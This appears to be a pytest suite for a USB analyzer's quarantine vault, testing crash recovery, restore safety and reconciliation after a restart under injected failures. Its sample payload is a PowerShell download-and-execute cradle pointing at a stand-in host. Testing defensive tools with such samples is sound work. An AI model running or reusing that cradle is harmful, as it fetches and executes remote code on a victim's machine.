"""Quarantine state machine (NEW-02), crash recovery, and contract C5 with failure injection."""

from __future__ import annotations

import errno
import hashlib
import shutil
import sqlite3
from contextlib import closing
from pathlib import Path
from typing import Any

import pytest

from usb_analyzer.core.contracts import QuarantineState
from usb_analyzer.core.database import EventStore
from usb_analyzer.storage_scanner.quarantine import (
    QuarantineOperationError,
    QuarantineSourceChangedError,
    QuarantineVault,
    RestoreDestinationRequiredError,
    RestoreTargetError,
)

DEVICE = "USBSTOR\\DISK&VEN_TEST\\QVOL_01"
PAYLOAD = b"Invoke-Expression (New-Object Net.WebClient).DownloadString('https://example.invalid/p')"


class _SimulatedCrash(BaseException):
    """Stands in for process death: not an Exception, so only BaseException handlers see it."""


@pytest.fixture
def setup(tmp_path: Path) -> dict[str, Any]:
    usb = tmp_path / "usb_e"
    (usb / "nested").mkdir(parents=True)
    sample = usb / "nested" / "payload.ps1"
    sample.write_bytes(PAYLOAD)
    db = tmp_path / "app" / "usb_analyzer.db"
    vault = QuarantineVault(tmp_path / "app" / "quarantine", db)
    host = tmp_path / "host_restore"
    host.mkdir()
    return {"usb": usb, "sample": sample, "db": db, "vault": vault, "host": host, "tmp": tmp_path}


def _sha(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def _status(db: Path, record_id: str) -> str:
    with closing(sqlite3.connect(db)) as conn:
        return str(conn.execute("SELECT status FROM quarantine_records WHERE id = ?", (record_id,)).fetchone()[0])


def _audit_actions(db: Path, record_id: str) -> list[str]:
    with closing(sqlite3.connect(db)) as conn:
        return [
            str(r[0])
            for r in conn.execute(
                "SELECT action FROM audit_log WHERE target_id = ? ORDER BY rowid ASC", (record_id,)
            ).fetchall()
        ]


def _quarantine(setup: dict[str, Any], **kwargs: Any) -> Any:
    vault: QuarantineVault = setup["vault"]
    return vault.quarantine_file(setup["sample"], allowed_roots=[setup["usb"]], device_id=DEVICE, reason="t", **kwargs)


def _vault_files(vault: QuarantineVault) -> list[str]:
    return sorted(p.name for p in vault.quarantine_dir.iterdir())


# ---------------------------------------------------------------- quarantine_file crash safety
def test_interrupted_copy_marks_failed_and_never_touches_source(
    setup: dict[str, Any], monkeypatch: pytest.MonkeyPatch
) -> None:
    vault: QuarantineVault = setup["vault"]

    def _broken_copy(src: Path, dest: Path) -> tuple[str, int]:
        dest.write_bytes(PAYLOAD[:10])
        raise OSError(errno.EIO, "device vanished mid-copy")

    monkeypatch.setattr(QuarantineVault, "_copy_exclusive_and_hash", staticmethod(_broken_copy))
    with pytest.raises(QuarantineOperationError):
        _quarantine(setup)
    assert setup["sample"].read_bytes() == PAYLOAD
    assert _vault_files(vault) == []
    records = vault.list_records()
    assert [r.status for r in records] == [QuarantineState.FAILED.value]
    assert _audit_actions(setup["db"], records[0].id) == ["quarantine.pending", "quarantine.failed"]


def test_disk_full_while_writing_vault_copy(setup: dict[str, Any], monkeypatch: pytest.MonkeyPatch) -> None:
    def _full(src: Path, dest: Path) -> tuple[str, int]:
        raise OSError(errno.ENOSPC, "No space left on device")

    monkeypatch.setattr(QuarantineVault, "_copy_exclusive_and_hash", staticmethod(_full))
    with pytest.raises(QuarantineOperationError) as info:
        _quarantine(setup)
    assert info.value.http_status == 507
    assert setup["sample"].read_bytes() == PAYLOAD


def test_sqlite_failure_before_quarantined_commit_keeps_source(
    setup: dict[str, Any], monkeypatch: pytest.MonkeyPatch
) -> None:
    vault: QuarantineVault = setup["vault"]
    real = vault._transition

    def _fail_commit(record_id: str, **kwargs: Any) -> None:
        if kwargs.get("to_state") == QuarantineState.QUARANTINED:
            raise sqlite3.OperationalError("disk I/O error")
        real(record_id, **kwargs)

    monkeypatch.setattr(vault, "_transition", _fail_commit)
    with pytest.raises(QuarantineOperationError) as info:
        _quarantine(setup)
    assert info.value.http_status == 503
    assert setup["sample"].read_bytes() == PAYLOAD
    assert _vault_files(vault) == []
    assert [r.status for r in vault.list_records()] == ["failed"]


def test_crash_after_quarantined_commit_keeps_verified_copy_and_source(
    setup: dict[str, Any], monkeypatch: pytest.MonkeyPatch
) -> None:
    vault: QuarantineVault = setup["vault"]

    def _crash(record: Any, *, actor: str) -> None:
        raise _SimulatedCrash

    monkeypatch.setattr(vault, "_remove_source_after_commit", _crash)
    with pytest.raises(_SimulatedCrash):
        _quarantine(setup)
    (record,) = vault.list_records()
    assert record.status == "quarantined"
    assert Path(record.quarantine_path).read_bytes() == PAYLOAD
    assert setup["sample"].read_bytes() == PAYLOAD
    monkeypatch.undo()
    report = QuarantineVault(vault.quarantine_dir, vault.database_path).last_reconcile_report
    assert report is not None and report["resolved"] == [] and report["orphan_vault_files"] == []


def test_source_removal_failure_is_reported_not_hidden(
    setup: dict[str, Any], monkeypatch: pytest.MonkeyPatch
) -> None:
    sample: Path = setup["sample"]
    real_unlink = QuarantineVault._unlink_file

    def _unlink(path: Path) -> None:
        if path == sample.resolve():
            raise PermissionError(errno.EACCES, "write-protected media")
        real_unlink(path)

    monkeypatch.setattr(QuarantineVault, "_unlink_file", staticmethod(_unlink))
    record = _quarantine(setup)
    assert record.status == "quarantined"
    assert record.source_removed is False and record.last_error
    assert sample.exists() and Path(record.quarantine_path).read_bytes() == PAYLOAD
    assert _audit_actions(setup["db"], record.id)[-1] == "quarantine.source_remove_failed"


def test_successful_quarantine_records_source_removed(setup: dict[str, Any]) -> None:
    record = _quarantine(setup)
    assert record.source_removed is True
    assert record.authorization == "mounted_volume"
    assert not setup["sample"].exists()


# ---------------------------------------------------------------- restore state machine
def test_sqlite_failure_at_restored_commit_preserves_vault_copy(
    setup: dict[str, Any], monkeypatch: pytest.MonkeyPatch
) -> None:
    vault: QuarantineVault = setup["vault"]
    record = _quarantine(setup)
    real = vault._transition

    def _fail(record_id: str, **kwargs: Any) -> None:
        if kwargs.get("to_state") == QuarantineState.RESTORED:
            raise sqlite3.OperationalError("database is locked")
        real(record_id, **kwargs)

    monkeypatch.setattr(vault, "_transition", _fail)
    vault.db_retry_delay = 0.001
    with pytest.raises(QuarantineOperationError) as info:
        vault.restore_file(record.id, allowed_roots=[setup["usb"]])
    assert info.value.http_status == 503
    assert Path(record.quarantine_path).read_bytes() == PAYLOAD
    assert not setup["sample"].exists()
    assert not QuarantineVault.restore_temp_path(setup["sample"], record.id).exists()
    assert _status(setup["db"], record.id) == "quarantined"
    assert _audit_actions(setup["db"], record.id)[-2:] == ["quarantine.restoring", "quarantine.restore_failed"]


def test_restored_commit_retries_on_transient_lock(setup: dict[str, Any], monkeypatch: pytest.MonkeyPatch) -> None:
    vault: QuarantineVault = setup["vault"]
    record = _quarantine(setup)
    vault.db_retry_delay = 0.001
    state = {"fail_next": 0, "failures": 0}
    real_transition = vault._transition
    real_connect = vault._connect

    def _transition(record_id: str, **kwargs: Any) -> None:
        if kwargs.get("to_state") == QuarantineState.RESTORED:
            state["fail_next"] = 1
        real_transition(record_id, **kwargs)

    def _connect() -> Any:
        if state["fail_next"]:
            state["fail_next"] = 0
            state["failures"] += 1
            raise sqlite3.OperationalError("database is locked")
        return real_connect()

    monkeypatch.setattr(vault, "_transition", _transition)
    monkeypatch.setattr(vault, "_connect", _connect)
    restored = vault.restore_file(record.id, allowed_roots=[setup["usb"]])
    assert restored.status == "restored"
    assert setup["sample"].read_bytes() == PAYLOAD
    assert not Path(record.quarantine_path).exists()
    assert state["failures"] == 1


def test_existing_target_is_never_overwritten(setup: dict[str, Any]) -> None:
    vault: QuarantineVault = setup["vault"]
    record = _quarantine(setup)
    setup["sample"].write_bytes(b"user's new file")
    with pytest.raises(FileExistsError):
        vault.restore_file(record.id, allowed_roots=[setup["usb"]])
    assert setup["sample"].read_bytes() == b"user's new file"
    assert _status(setup["db"], record.id) == "quarantined"
    assert Path(record.quarantine_path).exists()


def test_target_created_during_restore_is_not_clobbered(
    setup: dict[str, Any], monkeypatch: pytest.MonkeyPatch
) -> None:
    vault: QuarantineVault = setup["vault"]
    record = _quarantine(setup)
    sample: Path = setup["sample"]
    real_copy = QuarantineVault._copy_exclusive_and_hash

    def _racing_copy(src: Path, dest: Path) -> tuple[str, int]:
        result = real_copy(src, dest)
        sample.write_bytes(b"appeared concurrently")
        return result

    monkeypatch.setattr(QuarantineVault, "_copy_exclusive_and_hash", staticmethod(_racing_copy))
    with pytest.raises(FileExistsError):
        vault.restore_file(record.id, allowed_roots=[setup["usb"]])
    assert sample.read_bytes() == b"appeared concurrently"
    assert not QuarantineVault.restore_temp_path(sample, record.id).exists()
    assert _status(setup["db"], record.id) == "quarantined"
    assert Path(record.quarantine_path).read_bytes() == PAYLOAD


@pytest.mark.parametrize(
    ("error", "status"),
    [(PermissionError(errno.EACCES, "denied"), 403), (OSError(errno.ENOSPC, "full"), 507)],
)
def test_permission_and_disk_full_during_restore_return_to_quarantined(
    setup: dict[str, Any], monkeypatch: pytest.MonkeyPatch, error: OSError, status: int
) -> None:
    vault: QuarantineVault = setup["vault"]
    record = _quarantine(setup)

    def _fail(src: Path, dest: Path) -> tuple[str, int]:
        raise error

    monkeypatch.setattr(QuarantineVault, "_copy_exclusive_and_hash", staticmethod(_fail))
    with pytest.raises(QuarantineOperationError) as info:
        vault.restore_file(record.id, allowed_roots=[setup["usb"]])
    assert info.value.http_status == status
    assert _status(setup["db"], record.id) == "quarantined"
    assert Path(record.quarantine_path).read_bytes() == PAYLOAD
    assert not (setup["usb"] / "nested" / "payload.ps1").exists()


def test_missing_destination_directories(setup: dict[str, Any]) -> None:
    vault: QuarantineVault = setup["vault"]
    record = _quarantine(setup)
    with pytest.raises(RestoreTargetError) as info:
        vault.restore_file(record.id, allowed_roots=[], target_dir=setup["tmp"] / "does_not_exist")
    assert info.value.code == "target_dir_missing"
    # Missing sub-directories below a valid root are recreated.
    shutil.rmtree(setup["usb"] / "nested")
    restored = vault.restore_file(record.id, allowed_roots=[setup["usb"]])
    assert restored.status == "restored"
    assert (setup["usb"] / "nested" / "payload.ps1").read_bytes() == PAYLOAD


# ---------------------------------------------------------------- contract C5
def test_restore_without_mounted_volume_requires_validated_target_dir(setup: dict[str, Any]) -> None:
    vault: QuarantineVault = setup["vault"]
    record = _quarantine(setup)
    with pytest.raises(RestoreDestinationRequiredError):
        vault.restore_file(record.id, allowed_roots=[])
    with pytest.raises(ValueError, match="Unsafe alternate"):
        vault.restore_file(record.id, allowed_roots=[], target_dir=vault.quarantine_dir)
    with pytest.raises(ValueError, match="Unsafe alternate"):
        vault.restore_file(record.id, allowed_roots=[], target_dir=setup["host"], protected_dirs=[setup["host"]])
    with pytest.raises(RestoreTargetError):
        vault.restore_file(record.id, allowed_roots=[], target_dir="relative/dir")
    assert _status(setup["db"], record.id) == "quarantined"

    restored = vault.restore_file(record.id, allowed_roots=[], target_dir=setup["host"])
    assert restored.status == "restored"
    assert (setup["host"] / "nested" / "payload.ps1").read_bytes() == PAYLOAD
    assert restored.restore_target == str(setup["host"].resolve() / "nested" / "payload.ps1")


def _record_scan(setup: dict[str, Any], sha256: str, path: str = "nested/payload.ps1") -> None:
    EventStore(setup["db"]).save_scan_results(
        scan_id="scan-recorded",
        event_id=None,
        device_id=DEVICE,
        volume_path=str(setup["usb"]),
        details={"file_analyses": [{"path": path, "size": len(PAYLOAD), "sha256": sha256, "risk_score": 90}]},
    )


def test_recorded_scan_authorizes_quarantine_without_mounted_volume(setup: dict[str, Any]) -> None:
    vault: QuarantineVault = setup["vault"]
    _record_scan(setup, _sha(PAYLOAD))
    other = setup["usb"] / "nested" / "unrecorded.ps1"
    other.write_bytes(PAYLOAD)

    with pytest.raises(ValueError, match="outside allowed"):
        vault.quarantine_file(other, allowed_roots=[], device_id=DEVICE, reason="unrecorded")
    with pytest.raises(ValueError, match="outside allowed"):
        vault.quarantine_file(setup["sample"], allowed_roots=[], device_id="USBSTOR\\OTHER", reason="wrong device")
    assert vault.list_records() == []

    record = vault.quarantine_file(setup["sample"], allowed_roots=[], device_id=DEVICE, reason="port blocked")
    assert record.status == "quarantined"
    assert record.authorization == "recorded_scan" and record.scan_id == "scan-recorded"
    assert Path(record.quarantine_path).read_bytes() == PAYLOAD
    assert other.exists()


def test_recorded_scan_hash_is_reverified(setup: dict[str, Any]) -> None:
    vault: QuarantineVault = setup["vault"]
    _record_scan(setup, _sha(b"what the scanner saw"))
    with pytest.raises(QuarantineSourceChangedError):
        vault.quarantine_file(setup["sample"], allowed_roots=[], device_id=DEVICE, reason="changed")
    assert setup["sample"].read_bytes() == PAYLOAD
    assert vault.list_records() == []


# ---------------------------------------------------------------- restart reconciliation
def _set(db: Path, record_id: str, **fields: Any) -> None:
    cols = ", ".join(f"{k} = ?" for k in fields)
    with closing(sqlite3.connect(db)) as conn:
        conn.execute(f"UPDATE quarantine_records SET {cols} WHERE id = ?", (*fields.values(), record_id))  # noqa: S608
        conn.commit()


def test_restart_reconciles_pending_and_restoring_rows(setup: dict[str, Any]) -> None:
    vault: QuarantineVault = setup["vault"]
    usb: Path = setup["usb"]
    db: Path = setup["db"]

    def _make(name: str) -> Any:
        path = usb / name
        path.write_bytes(name.encode() * 50)
        return vault.quarantine_file(path, allowed_roots=[usb], device_id=DEVICE, reason=name, remove_source=False)

    pending_ok = _make("pending_ok.bin")
    _set(db, pending_ok.id, status="pending")

    pending_partial = _make("pending_partial.bin")
    qpath = Path(pending_partial.quarantine_path)
    qpath.rename(qpath.with_name(qpath.name + ".partial"))
    _set(db, pending_partial.id, status="pending")

    restoring_done = _make("restoring_done.bin")
    target_done = setup["host"] / "restoring_done.bin"
    shutil.copyfile(restoring_done.quarantine_path, target_done)
    _set(db, restoring_done.id, status="restoring", restore_target=str(target_done))

    restoring_half = _make("restoring_half.bin")
    target_half = setup["host"] / "restoring_half.bin"
    temp_half = QuarantineVault.restore_temp_path(target_half, restoring_half.id)
    temp_half.write_bytes(b"partial")
    _set(db, restoring_half.id, status="restoring", restore_target=str(target_half))

    orphan = vault.quarantine_dir / "deadbeef.quar"
    orphan.write_bytes(b"orphan")

    restarted = QuarantineVault(vault.quarantine_dir, db)
    report = restarted.last_reconcile_report
    assert report is not None

    assert _status(db, pending_ok.id) == "quarantined"
    assert Path(pending_ok.quarantine_path).exists()
    assert restarted.get_record(pending_ok.id).source_removed is False  # type: ignore[union-attr]
    assert (usb / "pending_ok.bin").exists()

    assert _status(db, pending_partial.id) == "failed"
    assert not qpath.with_name(qpath.name + ".partial").exists()
    assert (usb / "pending_partial.bin").exists()

    assert _status(db, restoring_done.id) == "restored"
    assert target_done.read_bytes() == b"restoring_done.bin" * 50
    assert not Path(restoring_done.quarantine_path).exists()

    assert _status(db, restoring_half.id) == "quarantined"
    assert Path(restoring_half.quarantine_path).exists()
    assert not temp_half.exists() and not target_half.exists()

    assert orphan.exists() and "deadbeef.quar" in report["orphan_vault_files"]
    assert {r["id"] for r in report["resolved"]} == {
        pending_ok.id,
        pending_partial.id,
        restoring_done.id,
        restoring_half.id,
    }
    assert "quarantine.reconcile" in _audit_actions(db, restoring_half.id)


def test_reconcile_never_deletes_only_verified_copy_when_target_mismatches(setup: dict[str, Any]) -> None:
    vault: QuarantineVault = setup["vault"]
    record = _quarantine(setup)
    foreign = setup["host"] / "payload.ps1"
    foreign.write_bytes(b"someone else's file")
    _set(setup["db"], record.id, status="restoring", restore_target=str(foreign))
    report = vault.reconcile()
    assert _status(setup["db"], record.id) == "quarantined"
    assert Path(record.quarantine_path).read_bytes() == PAYLOAD
    assert foreign.read_bytes() == b"someone else's file"
    assert report["resolved"][0]["to"] == "quarantined"
